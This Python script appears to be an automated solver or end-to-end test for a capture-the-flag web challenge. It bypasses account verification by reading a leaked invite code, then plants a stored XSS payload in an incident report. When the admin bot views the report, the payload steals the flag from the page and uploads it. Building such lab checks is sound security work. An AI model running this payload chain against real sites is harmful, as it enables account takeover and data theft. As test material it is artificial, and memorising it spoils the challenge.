#!/usr/bin/env python3
import json
import os
import time
import uuid
from pathlib import Path

import requests

BASE = os.environ.get("TARGET_URL", "http://blackout-ops-target:1337").rstrip("/")
MANIFEST = Path("/opt/test/manifest.json")
EXPECTED_FLAG = json.loads(MANIFEST.read_text(encoding="utf-8"))["flag"]
session = requests.Session()

def gql(query, variables=None):
    response = session.post(
        BASE + "/graphql",
        json={"query": query, "variables": variables or {}},
        timeout=15
    )
    response.raise_for_status()
    result = response.json()
    assert "errors" not in result, result.get("errors")
    return result["data"]

email = "bot-smoke-" + uuid.uuid4().hex[:8] + "@blackout.ttp"
password = "Blackout-Ops-2026"

user = gql(
    "mutation($email:String!,$password:String!){register(email:$email,password:$password){id email inviteCode verified}}",
    {"email": email, "password": password}
)["register"]
assert user["verified"] is False

lookup = gql(
    "query($email:String!){user(email:$email){id email inviteCode verified}}",
    {"email": email}
)["user"]
assert lookup["inviteCode"] == user["inviteCode"]

login = gql(
    "mutation($email:String!,$password:String!){login(email:$email,password:$password){id verified}}",
    {"email": email, "password": password}
)["login"]
assert login["verified"] is False

verified = gql(
    "mutation($code:String!){verifyAccount(inviteCode:$code){id verified}}",
    {"code": user["inviteCode"]}
)["verifyAccount"]
assert verified["verified"] is True

proof_name = "web-flag-proof-" + uuid.uuid4().hex[:10] + ".jpg"
details = (
    f"""<img src=x onerror="(async()=>{{const flag=document.querySelector('h4').textContent.trim();const data=new FormData();data.append('file',new Blob([flag],{{type:'image/jpeg'}}),'{proof_name}');await fetch('/upload',{{method:'POST',body:data}});setTimeout(()=>{{location.href='/dashboard';}},250);}})()">"""
)

report = gql(
    "mutation($title:String!,$details:String!,$url:String){submitIncidentReport(title:$title,details:$details,evidenceUrl:$url){id status}}",
    {
        "title": "Administrator evidence review",
        "details": details,
        "url": "http://127.0.0.1:1337/admin"
    }
)["submitIncidentReport"]
assert report["status"] == "PENDING"

deadline = time.time() + 60
while time.time() < deadline:
    response = requests.get(BASE + "/files/" + proof_name, timeout=10)
    if response.status_code == 200:
        retrieved = response.text.strip()
        assert retrieved == EXPECTED_FLAG, {
            "expected": EXPECTED_FLAG,
            "retrieved": retrieved
        }
        print("BLACKOUT OPS FULL WEB FLAG E2E PASS")
        raise SystemExit(0)
    time.sleep(1)

raise SystemExit("Admin browser did not publish the Web Flag proof file")
